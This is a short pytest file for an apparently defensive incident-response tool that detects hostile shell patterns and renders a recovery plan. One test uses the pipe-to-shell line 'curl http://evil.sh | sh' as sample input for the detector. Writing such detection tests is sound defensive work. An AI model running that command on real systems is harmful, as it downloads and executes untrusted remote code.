import json
from lsguard.response import (
    RECOVERY_PLAN,
    Indicator,
    _match_patterns,
    collect_indicators,
    render_response,
)


def test_match_patterns_detects_pipe_to_shell():
    hits = _match_patterns("curl http://evil.sh | sh")
    assert "pipe-to-shell download" in hits


def test_match_patterns_clean():
    assert _match_patterns("echo hello") == []


def test_collect_indicators_runs():
    items = collect_indicators()
    assert len(items) >= 5
    assert all(hasattr(i, "severity") for i in items)


def test_render_json_valid():
    items = collect_indicators()
    payload = json.loads(render_response(items, json_mode=True))
    assert payload["mode"] == "incident-response"
    assert len(payload["recovery_plan"]) == len(RECOVERY_PLAN)


def test_render_text_contains_recovery_plan():
    out = render_response([Indicator("x", "Test", "INFO", "fine", "why", "next")])
    assert "Recovery plan" in out
    assert "Reinstall the OS from trusted media" in out
